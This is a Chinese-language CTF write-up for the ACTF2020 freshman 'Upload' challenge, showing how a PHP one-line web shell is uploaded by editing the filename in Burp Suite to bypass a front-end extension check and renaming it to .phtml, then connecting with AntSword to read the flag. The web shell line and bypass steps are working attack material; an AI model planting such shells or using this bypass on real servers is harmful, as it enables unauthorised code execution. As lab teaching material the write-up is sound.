+++
title = '[ACTF2020 新生赛]Upload'
date = 2026-12-21T16:10:00+08:00
draft = false
categories = ['学习笔记', 'CTFwriteup']
summary = 'ACTF2020 新生赛的一道基础文件上传题：构造一句话木马，用 Burp Suite 抓包把文件后缀改成 .phtml 绕过前端校验，上传成功后用蚁剑连接拿到 flag。'
showToc = true
+++

这是一道相当基础的文件上传类型题目。鼠标悬停在页面中间的灯泡上，发现可以上传文件；随便选了一个 `1.docx` 上传，页面提示只能上传 `jpg`、`png`、`gif` 结尾的图片。

## 构造一句话木马

先在 txt 文档里写一个一句话木马：

```php
<?php @eval($_POST['123']);?>
```

## 抓包改后缀

利用 Burp Suite 抓取上传文件的数据包。我们发现，提交文件时检验后缀的工作在前端就已经完成了，所以先把一句话木马的 txt 文档后缀改成 `TEST.png`，再尝试提交。

![Burp Suite 抓包：把文件名改为 TEST.png，响应提示 Upload Success 并返回上传地址](/images/posts/actf2020-upload/01-burp-test-png.png)

修改后缀后显示成功提交，并且给出了文件上传的地址：

```text
./uplo4d/3fcc83d3a699fdfd378158b75cc60f60.png
```

## 改为 .phtml 再上传

但是这时候上传的是 png 文件，PHP 并不会解析里面的一句话木马。我们需要把后缀换成 PHP 会解析的，例如最常用的 `.phtml`。

显然，为了绕过前端的后缀检验，上传时用的还是 png 文件，所以可以在 Burp Suite 的重放器里修改文件的后缀，让它认为这是 phtml 文件并进行解析。

![Burp Suite 重放器中把 filename 改为 TEST.phtml](/images/posts/actf2020-upload/02-burp-test-phtml.png)

修改完再次上传，给出了新的上传地址：

```text
./uplo4d/9e4a4a6edb6d93c10d4bb2654bf5388b.phtml
```

![再次上传成功，返回 .phtml 文件的上传地址](/images/posts/actf2020-upload/03-burp-phtml-success.png)

## 蚁剑连接拿 flag

这时候使用蚁剑尝试连接，最后在根目录下发现一个叫 `flag` 的文件，打开就拿到了 flag。

## 小结

- 前端做的后缀校验并不可靠，抓包改一下文件名就能绕过；
- 上传的图片马需要改成 PHP 会解析的后缀（如 `.phtml`）才会被执行；
- 上传成功后就能用蚁剑连接，在服务器目录里找 flag。
